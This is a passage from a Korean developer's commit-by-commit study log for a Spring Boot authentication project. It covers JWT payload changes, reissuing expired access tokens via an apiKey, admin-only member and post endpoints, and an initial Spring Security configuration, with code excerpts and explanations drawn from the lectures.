**바꾼 점**
- [`AuthTokenService`](https://github.com/zoek1211/auth/blob/059/src/main/java/com/back/domain/member/member/service/AuthTokenService.java)
  - `genAccessToken`: payload `{id, username, name}`
  - `payload`: `name` 도 꺼낸다. **`username`·`name` 이 없는 토큰은 null**(무효) — 강사 코드에 없는 처리
- [`Member`](https://github.com/zoek1211/auth/blob/059/src/main/java/com/back/domain/member/member/entity/Member.java) — `Member(int id, String username, String name)`, `setName(name)`
- [`Rq.getActor`](https://github.com/zoek1211/auth/blob/059/src/main/java/com/back/global/rq/Rq.java) — `new Member(id, username, name)`
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/059/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) — 다시 `rq.getActor()` 만 (058 의 `MemberService` 주입 제거)
- 테스트: `AuthTokenServiceTest` t4(`containsOnlyKeys("id","username","name")`), **t7**(name 없는 옛 형식 토큰 → null),
  회원 t18·t19·t21·t22 에 이름 확인 복귀, t23 은 이제 "가입일만 null"

**핵심 코드**

```java
// AuthTokenService (059)
String genAccessToken(Member member) {
    ...
    return Ut.jwt.toString(secret, expireSeconds,
            Map.of("id", id, "username", username, "name", name));   // 86강: name 추가
}

Map<String, Object> payload(String accessToken) {
    ...
    String name = (String) parsedPayload.get("name");

    // 86강 이전 형식({id, username})의 토큰 → name 이 null → Map.of 가 NPE(500)
    // "필요한 정보가 없는 토큰" = 무효로 본다 → Rq 는 apiKey 로 인증 (이 저장소에서 추가)
    if (username == null || name == null) return null;

    return Map.of("id", id, "username", username, "name", name);
}
```

**실행 확인** — 토큰의 payload 에 `name` 이 보이고, 글 작성의 회원 SELECT 가 다시 사라졌습니다

![payload = {username, id, name, iat, exp} / 토큰으로 글 작성 → insert post 만](docs/images/curl-jwt-name.png)

**코드 읽기 — 86강: 정보표현 vs 쿼리 줄이기**
- 이번엔 쿼리를 줄이려고 claims 를 늘렸지만, **"쿼리를 최대한 줄여야 한다" 는 강박은 갖지 말자**는 것이 강의의 당부입니다.
- 둘이 충돌하면 **무조건 정보표현**이 이깁니다. 응답에 무엇을 담을지는 프론트엔드와의 약속이고, 쿼리가 몇 번 더 실행되는 것은 각 쿼리를 최적화하면 문제가 되지 않습니다.
- `name` 정도는 거의 모든 응답에 쓰이고 짧으니 넣을 만하지만, 가입일처럼 가끔 쓰는 정보까지 넣으면 모든 요청의 쿠키가 무거워집니다(85강).
- **옛 토큰 처리**: 059 를 배포하는 순간, 이미 발급된 `{id, username}` 토큰을 가진 사용자가 있습니다. 강사 코드는 `Map.of(..., "name", null)` 에서 NPE(500)가 납니다.
  이 저장소는 그런 토큰을 "무효" 로 보고 apiKey 로 인증합니다(t7). 다음 커밋(061, 88강)부터는 그 자리에서 **새 형식 토큰이 재발급**됩니다.
- `setName` 이 nickname 에 저장하는 것은 `getName` 이 nickname 을 돌려주는 것(7강)의 짝입니다. "이름 = nickname" 이라는 사실을 두 메서드만 압니다.

**남은 문제** — 내 정보를 토큰으로 조회하면 `createDate`·`modifyDate` 가 null (회원 t23) → 060

**확인**
- `./gradlew test` — 93개 통과 (1개 추가)
- bootRun → JWT 디코딩 + curl SQL 로그 (위 캡처)

## 060 · 내 정보는 최신성 보장 — findById

> 변경분: [`059...060`](https://github.com/zoek1211/auth/compare/059...060) · 강의 87강 · 강사 [`087`](https://github.com/jhs512/p-14181-2/tree/087)

`내 정보 조회` 처럼 **지금 값**이 보장돼야 하는 곳은 JWT 에 의존하면 안 되고 DB 조회가 필수입니다.

**바꾼 점**
- [`ApiV1MemberController.me`](https://github.com/zoek1211/auth/blob/060/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) —
  `rq.getActor()` → `memberService.findById(rq.getActor().getId()).get()`
- 회원 t23: 토큰 인증의 `createDate`·`modifyDate` 가 채워짐 (057 의 남은 문제 해결)
- 회원 **t24**(신규): 토큰의 `name` 이 옛 값("옛이름")이어도 응답은 DB 의 현재 이름

**핵심 코드**

```java
// ApiV1MemberController.me (060)
// rq.getActor() 는 인증(누구인가?)에만 쓰고, 보여 줄 정보는 그 id 로 DB 에서 (87강)
Member actor = memberService.findById(rq.getActor().getId()).get();
```

**실행 확인**

![토큰으로 내 정보 → select member where id=? 1회, createDate 채워짐](docs/images/curl-me-find-by-id.png)

**코드 읽기**
- **JWT = 발급 시점의 사진**: 이름을 바꿔도 이미 발급된 토큰은 만료될 때까지(최대 20분) 옛 이름을 갖고 있습니다. t24 가 이 상황을 흉내 냅니다.
  글 작성자 이름처럼 "조금 늦게 반영돼도 되는" 곳은 토큰 값(059)을, 내 정보처럼 "지금 값" 이어야 하는 곳은 DB 값을 씁니다.
- **인증과 정보 조회를 나눠 생각하기**: 인증(누구인가)은 여전히 토큰만으로 SQL 0회입니다. SELECT 1회는 **응답을 만들기 위한** 조회입니다.
  057 이전(75강)의 "인증을 위해 findById" 와는 의미가 다릅니다.
- `.get()` 이 실패하는 경우(토큰은 유효한데 그 사이 탈퇴한 회원)는 `NoSuchElementException` → 404-1 입니다(GlobalExceptionHandler).

**남은 문제** — 토큰이 **만료**되면 apiKey 로 인증은 되지만 새 토큰을 주지 않아, 그 뒤 모든 요청이 apiKey SELECT 를 합니다 → 061

**확인**
- `./gradlew test` — 94개 통과 (1개 추가)
- bootRun → curl (위 캡처)

## 061 · 액세스 토큰이 무효하면 apiKey 로 재발급 (응답 헤더 + 쿠키)

> 변경분: [`060...061`](https://github.com/zoek1211/auth/compare/060...061) · 강의 88강 · 강사 [`088`](https://github.com/jhs512/p-14181-2/tree/088), [`088-2`](https://github.com/jhs512/p-14181-2/tree/088-2)

토큰이 만료되면 지금까지는 apiKey 로 **인증만** 했습니다. 이제 그 자리에서 **새 액세스 토큰을 발급해 응답에 실어 줍니다.**
다음 요청부터는 다시 토큰만으로(SQL 0회) 인증됩니다. 3부의 마지막 퍼즐입니다.

**바꾼 점**
- [`Rq.getActor`](https://github.com/zoek1211/auth/blob/061/src/main/java/com/back/global/rq/Rq.java)
  - `isAccessTokenExists`, `isAccessTokenValid` 두 플래그
  - 토큰이 **있었는데 무효**면 → `genAccessToken(member)` → `setCookie("accessToken", ...)` + `setHeader("Authorization", ...)`
- `Rq.setHeader(name, value)` (private) — `resp.setHeader`, null 은 빈 값
- 테스트 3개: t25(헤더 방식 재발급 — 헤더 == 쿠키, 새 토큰의 payload 가 user1), t26(유효한 토큰·토큰 없음 → 재발급 없음), t27(쿠키 방식 — 만료 쿠키 → 새 쿠키)

**핵심 코드**

```java
// Rq.getActor (061)
boolean isAccessTokenExists = !accessToken.isBlank();
boolean isAccessTokenValid = false;

if (isAccessTokenExists) {
    Map<String, Object> payload = memberService.payload(accessToken);
    if (payload != null) {
        member = new Member(id, username, name);
        isAccessTokenValid = true;
    }
}

if (member == null)
    member = memberService.findByApiKey(apiKey).orElseThrow(...);   // apiKey = 리프레시 토큰 역할

// 88강: 토큰을 보냈는데 무효였다 = 만료됐을 가능성이 크다 → 새 토큰을 두 곳으로
if (isAccessTokenExists && !isAccessTokenValid) {
    String actorAccessToken = memberService.genAccessToken(member);

    setCookie("accessToken", actorAccessToken);      // 브라우저: 쿠키가 자동으로 바뀐다
    setHeader("Authorization", actorAccessToken);    // 앱 등: 이 값으로 저장해 둔 토큰을 바꾼다
}
```

**실행 확인**

![무효 토큰 → 200 + Set-Cookie·Authorization 새 토큰, SQL api_key 1회 / 새 토큰으로 → 인증 SQL 없음 / 유효하면 재발급 없음](docs/images/curl-reissue.png)

**코드 읽기 — 재발급을 누가 하나?** (강의 노트 88강)

| 방식 | 클라이언트가 할 일 |
|---|---|
| 프론트가 재발급 | 매 요청마다 `401` 이면 → 재발급 API 호출 → 새 토큰 저장 → **원래 요청 재시도**. 모든 fetch 에 이 로직이 필요하다 |
| 백엔드가 재발급 v1 (`Authorization` 헤더) | 매 요청에 `Bearer {apiKey} {accessToken}`. 응답에 `Authorization` 헤더가 있으면 저장해 둔 토큰만 교체. **요청은 실패하지 않는다** |
| 백엔드가 재발급 v2 (쿠키) | **아무것도 없음.** `credentials: "include"` 만. 쿠키가 따라가고, 새 토큰도 `Set-Cookie` 로 자동 교체. HttpOnly 라 JS 가 토큰을 만질 일도 없다 |

- 이 저장소는 v1·v2 를 **둘 다** 지원합니다(헤더가 있으면 헤더, 없으면 쿠키 — 51강). 그래서 재발급도 두 곳으로 보냅니다.
- **왜 "토큰이 있었는데 무효" 일 때만?** 토큰을 아예 안 보낸 클라이언트(예: Postman 의 `Bearer user1`)는 토큰을 쓰지 않는 쪽일 수 있습니다. 매번 새 토큰을 만들어 주는 것은 낭비입니다(t26).
- **실행 캡처의 SQL 이 1회인 이유**: `findByApiKey` 로 읽은 회원이 영속성 컨텍스트(1차 캐시)에 있어서, `me()` 의 `findById` 는 SELECT 없이 캐시에서 꺼냅니다(같은 트랜잭션, 83강).
- **브라우저 JS 로 `Authorization` 응답 헤더를 읽으려면**: 다른 도메인이면 CORS 의 `Access-Control-Expose-Headers: Authorization` 이 필요합니다. 쿠키 방식(v2)은 이 고민이 없습니다. (CORS 는 범위 밖)

**남은 문제** — 실제로 **시간이 지나 만료된** 토큰에서도 되는지는 아직 눈으로 확인하지 않았습니다(테스트는 만료 -1초 토큰) → 062

**확인**
- `./gradlew test` — 97개 통과 (3개 추가)
- bootRun → curl -i (위 캡처)

## 062 · 실제 만료 → 재발급 확인 (Postman 응답 헤더로 토큰 갱신)

> 변경분: [`061...062`](https://github.com/zoek1211/auth/compare/061...062) · 강의 89강 · 강사 [`089`](https://github.com/jhs512/p-14181-2/tree/089), [`089-2`](https://github.com/jhs512/p-14181-2/tree/089-2)

정말로 **시간이 지나** 만료된 토큰도 재발급되는지 눈으로 확인합니다. 강사는 설정 파일의 만료를 10초로 바꿨다가(089) 20분으로 되돌립니다(089-2).
이 저장소는 설정 파일은 건드리지 않고 **실행 인자**로 10초를 줍니다. 결과가 같고 되돌릴 커밋도 필요 없습니다.

**바꾼 점**
- [`postman/auth.postman_collection.json`](https://github.com/zoek1211/auth/blob/062/postman/auth.postman_collection.json)
  - **콜렉션 레벨 Post-response 스크립트**: 응답 헤더 `Authorization` 이 있으면 `{{accessToken}}` 교체 (강의 노트 88강)
  - `내 정보 - 무효 accessToken → 재발급 (88강)`: `Bearer {{apiKey}} wrong-access-token` → 새 토큰이 헤더·쿠키·콜렉션 변수에
  - `내 정보 - 재발급 받은 토큰으로 (88강)`: `Bearer wrong-api-key {{accessToken}}` → 200 유저1, 재발급 없음
- 회원 **t28**: 로그인 → (만료) → 요청 성공 + 새 쿠키 → 새 쿠키로 재발급 없이 — 브라우저 흐름 전체

**핵심 코드**

```js
// Postman 콜렉션 Post-response (모든 요청 뒤에 실행)
const accessToken = pm.response.headers.get("Authorization");

if (!accessToken) {      // 대부분의 응답은 여기서 끝
  return;
}

pm.collectionVariables.set("accessToken", accessToken);   // 이후 {{accessToken}} 은 새 토큰
```

**실행 확인 ① — 만료 10초** (`--custom.accessToken.expirationSeconds=10`, curl 의 쿠키 저장소 `jar` = 브라우저)

![로그인 → 바로: id SELECT / 11초 후: Set-Cookie 새 토큰 + api_key SELECT / 그 직후: 다시 id SELECT](docs/images/curl-expire-10s.png)

**실행 확인 ② — Postman CLI** (2회 연속 requests 24 · assertions 29 · failed 0)

![재발급 요청에서 accessToken 교체 로그, 다음 요청은 재발급 없음](docs/images/postman-reissue.png)

**코드 읽기**
- **사용자는 아무것도 하지 않았습니다.** 11초 뒤 요청도 200 이고, 쿠키 저장소의 토큰만 조용히 바뀌었습니다. 이것이 88강 표의 "백엔드 재발급 v2(쿠키)" 입니다.
- **설정은 실행 인자로 덮어쓸 수 있다**: 스프링 부트는 `--키=값` 실행 인자가 `application.yaml` 보다 우선합니다. 실험 때문에 설정 파일을 바꿨다 되돌리는 커밋 두 개(089, 089-2)가 필요 없습니다.
  운영에서 시크릿 키를 환경 변수로 덮어쓰는 것(V4 Open Question 3)도 같은 원리입니다.
- **Postman 콜렉션 스크립트의 실행 순서**: 콜렉션 → 폴더 → 요청 순으로 실행됩니다. 그래서 요청의 테스트에서 이미 교체된 `{{accessToken}}` 을 확인할 수 있습니다.
- t28 은 기다리지 않으려고 "만료 시각이 과거인 토큰" 으로 20분 경과를 흉내 냅니다. 서버 입장에서 둘은 같습니다(`exp` 만 봄).

**Part A 완료** — 3부 「Access Token(JWT)」 끝. 유효한 토큰: 인증 SQL 0회 / 만료·위조: apiKey 로 인증 + 재발급 / apiKey 없음: 401-1.

**확인**
- `./gradlew test` — 98개 통과 (1개 추가)
- bootRun(만료 10초) → curl (캡처 ①), Postman CLI 2회 연속 (캡처 ②)

# V5 · Part B — 스프링 시큐리티 도입 준비 (90~112강)

> 4부 「스프링 시큐리티」 · 이슈 #51~#61. 관리자 API 로 "액션마다 인증/인가" 문제를 만들고, 시큐리티·BCrypt·커스텀 인증 필터를 **준비**합니다.
> 아직 시큐리티로 인가하지는 않습니다(전부 `permitAll`) — 113강 이후.

## 063 · 관리자용 회원 다건조회 GET /api/v1/adm/members

> 변경분: [`062...063`](https://github.com/zoek1211/auth/compare/062...063) · 강의 90강 · 강사 [`090`](https://github.com/jhs512/p-14181-2/tree/090), [`090-2`](https://github.com/jhs512/p-14181-2/tree/090-2), [`090-3`](https://github.com/jhs512/p-14181-2/tree/090-3)

**바꾼 점**
- [`ApiV1AdmMemberController`](https://github.com/zoek1211/auth/blob/063/src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java) (신규) — `GET /api/v1/adm/members` → `List<MemberWithUsernameDto>`
- [`MemberWithUsernameDto`](https://github.com/zoek1211/auth/blob/063/src/main/java/com/back/domain/member/member/dto/MemberWithUsernameDto.java) (신규) — `MemberDto` + `username`
- `MemberService.findAll()`
- [`ApiV1AdmMemberControllerTest`](https://github.com/zoek1211/auth/blob/063/src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java) t1 — 목록 전체 필드, password·apiKey 없음

**핵심 코드**

```java
// ApiV1AdmMemberController (063)
@RestController
@RequestMapping("/api/v1/adm/members")       // /adm/ 으로 일반 API 와 경로를 나눈다
public class ApiV1AdmMemberController {
    @GetMapping
    @Transactional(readOnly = true)
    public List<MemberWithUsernameDto> getItems() {          // RsData 없이 DTO 그대로
        return memberService.findAll().stream()
                .map(MemberWithUsernameDto::new)
                .toList();
    }
}
```

**실행 확인**

![인증 없이 /api/v1/adm/members → 모든 회원의 username](docs/images/curl-adm-members-open.png)

**코드 읽기**
- **DTO 를 하나 더 만든 이유**: `MemberDto` 는 최소공개원칙(18강)으로 `username` 을 뺐습니다. 관리자에게는 아이디가 필요하지만,
  `MemberDto` 에 넣으면 그것을 쓰는 **모든 응답**에 아이디가 새어 나갑니다. "누가 보느냐" 에 따라 DTO 를 나눕니다.
- **`/adm/` 경로**: 관리자 API 를 경로로 구분해 두면, 나중에 시큐리티에서 `/api/v1/adm/**` 한 줄로 "관리자만" 을 걸 수 있습니다(4부의 목표).
- **90강 — 시큐리티가 말하는 인증·인가·로그인**

  | 용어 | 뜻 | 질문 |
  |---|---|---|
  | 인증 | 매 요청마다, 요청에 담긴 인증정보가 유효한지 확인하고 **누가 보냈는지** 알아내기 | "이 요청을 보낸 너는 누구니?" |
  | 인가 | 인증 후, 그 사람이 **이 URL(액션)** 에 접근할 권한이 있는지 | "너가 누군지는 알겠고, 여기 들어올 수 있니?" |
  | 로그인 | username·password 를 주고 **인증정보를 받는** 행위 | (인증과 전혀 다르다) |

  "글 수정 시 작성자 본인인가" 도 넓은 의미의 인가지만, 시큐리티의 인가는 **URL 접근 권한만** 뜻합니다. 그래서 `checkActorCanModify`(36강)는 계속 엔티티에 남습니다.

**남은 문제** — 로그인도 안 한 사람이 **모든 회원의 아이디**를 볼 수 있습니다(위 캡처) → 066(93강). 그 전에 내 정보(064)와 단건조회(065)부터.

**확인**
- `./gradlew test` — 99개 통과 (1개 추가)
- bootRun → curl (위 캡처)

## 064 · 내 정보 응답 간소화 (MemberWithUsernameDto, RsData 없이)

> 변경분: [`063...064`](https://github.com/zoek1211/auth/compare/063...064) · 강의 91강 · 강사 [`091`](https://github.com/jhs512/p-14181-2/tree/091), [`091-2`](https://github.com/jhs512/p-14181-2/tree/091-2)

내 정보 API 를 관리자 API 와 같은 모양으로 맞춥니다. **RsData 껍데기를 벗기고**, 본인 정보이므로 **`username` 을 추가**합니다.

**바꾼 점**
- [`ApiV1MemberController.me`](https://github.com/zoek1211/auth/blob/064/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — `RsData<MemberDto>` → `MemberWithUsernameDto`
- 회원 테스트: `/me` 성공 응답의 `$.data.x` → `$.x`, `resultCode`·`msg` 검사 삭제, t8 은 `username` 있음·`resultCode` 없음 확인 (이 시점 계약)
- Postman: 내 정보 요청 5개의 `data.name` → `name`, 첫 요청은 `username` 확인

**핵심 코드**

```java
// ApiV1MemberController.me (064)
@GetMapping("/me")
@Transactional(readOnly = true)
public MemberWithUsernameDto me() {
    Member actor = memberService.findById(rq.getActor().getId()).get();   // 87강

    return new MemberWithUsernameDto(actor);   // 91강: 껍데기 없이 데이터만
}
```

**실행 확인**

![내 정보 → {id, createDate, modifyDate, username, name} / 인증 없음 → RsData 401-1](docs/images/curl-me-simple.png)

**코드 읽기**
- **성공은 데이터만, 실패는 RsData**: 성공 응답에서 `resultCode: "200-1"` 과 `msg` 는 HTTP 200 이 이미 말해 주는 내용입니다.
  실패는 여전히 `ServiceException` → `GlobalExceptionHandler` 가 RsData 로 응답하므로, 클라이언트는 "200 이면 본문이 데이터, 아니면 RsData" 로 읽으면 됩니다.
- **username 을 줘도 되나?** `MemberDto` 에서 뺀 이유(18강)는 "남에게" 보이기 때문이었습니다. 내 정보는 **본인만** 볼 수 있으니 괜찮습니다.
  apiKey 는 여전히 주지 않습니다(신분증은 로그인 응답에서만).
- **계약이 바뀐 커밋**: 테스트를 지우지 않고 그 시점 계약에 맞게 고쳤습니다(CLAUDE.md 규칙). Postman 콜렉션도 같은 커밋에서 고쳐야 CLI 가 계속 통과합니다.

**확인**
- `./gradlew test` — 99개 통과 (계약 변경으로 수정만)
- Postman CLI — requests 24 · assertions 29 · failed 0
- bootRun → curl (위 캡처)

## 065 · 관리자용 회원 단건조회 GET /api/v1/adm/members/{id}

> 변경분: [`064...065`](https://github.com/zoek1211/auth/compare/064...065) · 강의 92강 · 강사 [`092`](https://github.com/jhs512/p-14181-2/tree/092), [`092-2`](https://github.com/jhs512/p-14181-2/tree/092-2)

**바꾼 점**
- [`ApiV1AdmMemberController.getItem(id)`](https://github.com/zoek1211/auth/blob/065/src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java) → `MemberWithUsernameDto`
- 테스트: t2(단건 200), **t5**(없는 id → 404-1, 강의에 없음)

**핵심 코드**

```java
// ApiV1AdmMemberController.getItem (065)
@GetMapping("/{id}")
@Transactional(readOnly = true)
public MemberWithUsernameDto getItem(@PathVariable int id) {
    Member member = memberService.findById(id).get();   // 없으면 NoSuchElementException → 404-1

    return new MemberWithUsernameDto(member);
}
```

**코드 읽기**
- **없는 id 는 누가 처리하나?** 컨트롤러는 `.get()` 만 부릅니다. 비어 있으면 `NoSuchElementException` 이 나고, `GlobalExceptionHandler` 가 404-1 로 바꿉니다.
  글 단건조회(`/api/v1/posts/{id}`)와 같은 규칙이라 컨트롤러마다 "없을 때" 코드를 반복하지 않습니다. t5 가 이 약속을 관리자 API 에서도 고정합니다.
- 다건·단건 모두 **아직 누구나** 호출할 수 있습니다 → 다음 커밋에서 관리자만.

**확인**
- `./gradlew test` — 101개 통과 (2개 추가)
- 실행 확인은 066 캡처(관리자·일반 회원 비교)에 함께

## 066 · 관리자 API 는 관리자만 — Member.isAdmin(), 403-1

> 변경분: [`065...066`](https://github.com/zoek1211/auth/compare/065...066) · 강의 93강 · 강사 [`093`](https://github.com/jhs512/p-14181-2/tree/093), [`093-2`](https://github.com/jhs512/p-14181-2/tree/093-2)

**바꾼 점**
- [`Member.isAdmin()`](https://github.com/zoek1211/auth/blob/066/src/main/java/com/back/domain/member/member/entity/Member.java) — username 이 `system`·`admin` 이면 true
- [`ApiV1AdmMemberController`](https://github.com/zoek1211/auth/blob/066/src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java) — 두 메서드 모두 `rq.getActor()` + `if (!actor.isAdmin()) throw 403-1`
- 테스트: 관리자 테스트는 admin 으로, t3·t4(user1 → 403-1), **t6**(인증 없음 → 401-1), **`MemberTest`**(신규, isAdmin 단위 테스트)
- Postman: **`관리자`** 폴더 — 회원 다건(admin 200), 일반 회원(403-1), 회원 단건(admin 200)

**핵심 코드**

```java
// ApiV1AdmMemberController (066) — 두 메서드에 똑같이
Member actor = rq.getActor();                         // 인증: 너는 누구니? (실패 → 401)

if (!actor.isAdmin())                                 // 인가: 여기 들어올 수 있니? (실패 → 403)
    throw new ServiceException("403-1", "권한이 없습니다.");

// Member (066)
public boolean isAdmin() {
    if ("system".equals(username)) return true;
    if ("admin".equals(username)) return true;
    return false;
}
```

**실행 확인**

![admin → 200 / user1 → 403-1 / 인증 없음 → 401-1 / 단건 200 / 없는 id 404-1](docs/images/curl-adm-members.png)

**코드 읽기**
- **401 vs 403**: 401 은 "누군지 모름"(인증 실패 — 로그인하면 해결될 수도), 403 은 "누군지 알지만 권한 없음"(인가 실패 — 로그인해도 안 됨). t6 이 순서를 고정합니다: 인증 정보가 없으면 권한을 따지기 전에 401.
- **`isAdmin()` 이 엔티티에 있는 이유**: "누가 관리자인가" 는 회원의 규칙입니다(36강의 `checkActorCanModify` 와 같은 생각). 권한 컬럼이 생기면 이 메서드만 바뀝니다.
  username 만으로 판단하므로 **토큰으로 만든 회원 객체(84강)도 DB 없이** 판단할 수 있습니다(`MemberTest`).
- **이 커밋의 진짜 주제는 "복붙"** 입니다. 두 메서드 첫머리의 세 줄이 똑같습니다. 관리자 API 가 10개면 30줄, 하나라도 빠뜨리면 그 API 는 063 처럼 누구에게나 열립니다.
  90강 노트의 말 그대로 "스프링 시큐리티가 없다면 관리자용 컨트롤러의 모든 엔드포인트마다 인증/인가 체크 로직을 구현해야 한다" 입니다.

**확인**
- `./gradlew test` — 105개 통과 (4개 추가)
- Postman CLI — requests 27 · assertions 32 · failed 0
- bootRun → curl (위 캡처)

## 067 · 관리자용 글 수 GET /api/v1/adm/posts/count

> 변경분: [`066...067`](https://github.com/zoek1211/auth/compare/066...067) · 강의 94~95강 · 강사 [`094`](https://github.com/jhs512/p-14181-2/tree/094), [`094-2`](https://github.com/jhs512/p-14181-2/tree/094-2), [`094-3`](https://github.com/jhs512/p-14181-2/tree/094-3)

**바꾼 점**
- [`ApiV1AdmPostController`](https://github.com/zoek1211/auth/blob/067/src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java) (신규) — `GET /api/v1/adm/posts/count` → `AdmPostCountResBody(long all)`, 관리자만
- [`ApiV1AdmPostControllerTest`](https://github.com/zoek1211/auth/blob/067/src/test/java/com/back/domain/post/post/controller/ApiV1AdmPostControllerTest.java) (신규) — t1(admin 200), **t2**(user1 403-1, 인증 없음 401-1 — 강사 094-3 에 없는 테스트)
- Postman `관리자` 폴더에 `글 수 (94강)`

**핵심 코드**

```java
// ApiV1AdmPostController.count (067)
@GetMapping("/count")
@Transactional(readOnly = true)
public AdmPostCountResBody count() {
    Member actor = rq.getActor();                         // ┐ 93강과 똑같은 세 줄 (입구컷, 95강)
    if (!actor.isAdmin())                                 // │
        throw new ServiceException("403-1", "권한이 없습니다.");  // ┘

    return new AdmPostCountResBody(postService.count());  // 여기까지 왔으면 관리자
}
```

**실행 확인** — Swagger UI 에서 Authorize(`user1`) → 글 수 → 403-1

![Swagger: Bearer user1 로 /api/v1/adm/posts/count → 403 권한이 없습니다.](docs/images/swagger-adm-count-403.png)

**코드 읽기**
- **95강 — 입구컷을 초반에 할수록 이후 로직이 간결해진다**: "안 되면 끝" 인 검사(인증·인가·존재 여부)를 맨 앞에서 `throw` 하면, 나머지 코드는 `if` 중첩 없이 "정상인 경우" 만 다룹니다.
  더 앞으로 당기면? 컨트롤러에 들어오기도 **전**(필터) — 그것이 스프링 시큐리티입니다.
- **숫자 하나를 왜 객체로?** `{"all": 7}` 처럼 감싸 두면 "오늘 쓴 글 수" 같은 통계를 필드로 추가해도 기존 클라이언트가 깨지지 않습니다.
- **99강의 "미래의 모습"** (강의 노트): 이 컨트롤러에서 `private final Rq rq;` 와 첫 세 줄을 지운 코드입니다. 시큐리티가 컨트롤러 앞에서 인증·인가를 끝내 주면 컨트롤러는 **자기 일만** 합니다.

**확인**
- `./gradlew test` — 107개 통과 (2개 추가)
- Postman CLI — requests 28 · assertions 33 · failed 0
- bootRun → Swagger UI (위 캡처)

## 068 · 스프링 시큐리티 도입 + SecurityConfig (전부 허용, CSRF off, H2 iframe)

> 변경분: [`067...068`](https://github.com/zoek1211/auth/compare/067...068) · 강의 96~103강 · 강사 [`096`](https://github.com/jhs512/p-14181-2/tree/096), [`097`](https://github.com/jhs512/p-14181-2/tree/097)

**바꾼 점**
- [`build.gradle.kts`](https://github.com/zoek1211/auth/blob/068/build.gradle.kts) — `spring-boot-starter-security`, `spring-boot-starter-security-test` (버전은 부트가 관리)
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/068/src/main/java/com/back/global/security/SecurityConfig.java) (신규) — `permitAll`, `frameOptions(sameOrigin)`, `csrf.disable`
- [`SecurityConfigTest`](https://github.com/zoek1211/auth/blob/068/src/test/java/com/back/global/security/SecurityConfigTest.java) (신규, 강의에 없음) — 공개 API 200·`WWW-Authenticate` 없음, CSRF 토큰 없이 POST 200, `X-Frame-Options: SAMEORIGIN`

강사는 의존성(096)과 설정(097)을 나눴지만, 의존성만 넣으면 **테스트 107개 중 76개가 실패**합니다(401·302). 각 커밋은 테스트를 통과해야 하므로 한 커밋으로 합치고, 096 상태는 아래 캡처로 남겼습니다.

**96강 — 의존성만 넣었을 때** (아무 설정 없음)

![콘솔에 generated security password / 글 목록 401 + WWW-Authenticate: Basic / 로그인 API 도 401 / 브라우저 요청은 302 /login](docs/images/curl-security-default.png)

브라우저로 `/api/v1/posts` 를 열면 시큐리티가 만든 로그인 폼으로 보내집니다.

![Please sign in — 시큐리티 기본 로그인 폼](docs/images/security-default-login.png)

**핵심 코드**

```java
// SecurityConfig (068)
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) {
    http
            .authorizeHttpRequests(auth -> auth
                    .requestMatchers("/favicon.ico").permitAll()
                    .requestMatchers("/h2-console/**").permitAll()
                    .requestMatchers("/**").permitAll()          // 지금은 전부 허용 — 인가는 아직 컨트롤러가
                    .anyRequest().authenticated()
            )
            .headers(headers -> headers
                    .frameOptions(HeadersConfigurer.FrameOptionsConfig::sameOrigin)   // H2 콘솔은 iframe
            )
            .csrf(AbstractHttpConfigurer::disable);              // 98강

    return http.build();
}
```

**97강 — 설정 후**

![글 목록 200 + X-Frame-Options SAMEORIGIN / CSRF 토큰 없이 로그인 200](docs/images/curl-security-config.png)

**코드 읽기 — 96~103강 이론**
- **96강 — 시큐리티는 우리를 모른다**: 의존성을 넣는 순간 시큐리티는 "로그인한 사람만 모든 기능" 이라는 **자기 규칙**으로 움직입니다.
  자체 user 테이블(콘솔의 generated password)을 갖고, 우리 apiKey·JWT·쿠키는 모릅니다. 그래서 우리 로그인 API 조차 막혔습니다.

  | | 직접 구현(지금) | 스프링 시큐리티(목표) |
  |---|---|---|
  | 방식 | 컨트롤러 안의 if 문 | 설정·어노테이션으로 **선언** |
  | 위치 | 각 액션 메서드 | **필터** — 컨트롤러 전 |
  | 변경 | 여러 곳 수정 | 설정 한 곳 |
  | 일관성 | 개발자마다 다름 | 프레임워크가 보장 |
- **97강 — 설정 세 가지**
  - `permitAll`: 아직 시큐리티가 우리 인증을 이해하지 못하므로 일단 다 열고, 지금처럼 컨트롤러가 인증·인가합니다.
  - `frameOptions(sameOrigin)`: 시큐리티는 기본으로 `X-Frame-Options: DENY`(클릭재킹 방어)를 붙입니다. H2 콘솔은 화면을 iframe 으로 그리므로 같은 사이트 안에서는 허용.
  - `csrf.disable`: 켜 두면 POST·PUT·DELETE 에 시큐리티가 발급한 CSRF 토큰이 필요합니다. REST API 는 그 토큰을 받을 폼 페이지가 없습니다.
- **98강 — REST API 에서 CSRF 방어를 안 해도 되는 이유, 쿠키의 SameSite**

  | SameSite | 쿠키 전송 | 보안 |
  |---|---|---|
  | `None` | 다른 사이트에서 온 요청에도 (HTTPS 필수) | 낮음 |
  | `Lax` (2020년 이후 브라우저 **기본값**) | 같은 사이트 + 다른 사이트의 **링크·GET 폼**만 | 보통 |
  | `Strict` | 같은 사이트만 | 높음 |

  CSRF 는 "다른 사이트가 내 브라우저의 쿠키를 이용해 몰래 **POST**" 하는 공격입니다. `Lax` 면 다른 사이트의 POST 에는 쿠키가 실리지 않습니다.
  전제: 상태를 바꾸는 요청은 GET 이 아닌 POST·PUT·DELETE 로(이 API 가 그렇다), CORS 로 허용 도메인을 엄격히.

  | 상황 | 추천 저장소 |
  |---|---|
  | 프론트·백 도메인을 맞출 수 있다 (`www.slog.gg` ↔ `api.slog.gg`) | **쿠키**(HttpOnly, SameSite=Lax) + fetch `credentials: "include"` |
  | 그 외 | **localStorage** + `Authorization` 헤더 |
- **99강 — 미래의 모습**: `ApiV1AdmPostController` 에서 `rq` 와 첫 세 줄이 사라진 코드(067 참고). 지금: 요청 → **컨트롤러에서** 인증·인가 / 목표: 요청 → **시큐리티가** 인증·인가 → 컨트롤러.
  시큐리티가 모르는 것: DB(Member), JWT(accessToken), apiKey(refreshToken), 둘을 같이 쓴다는 것, 헤더와 쿠키를 둘 다 허용한다는 것.
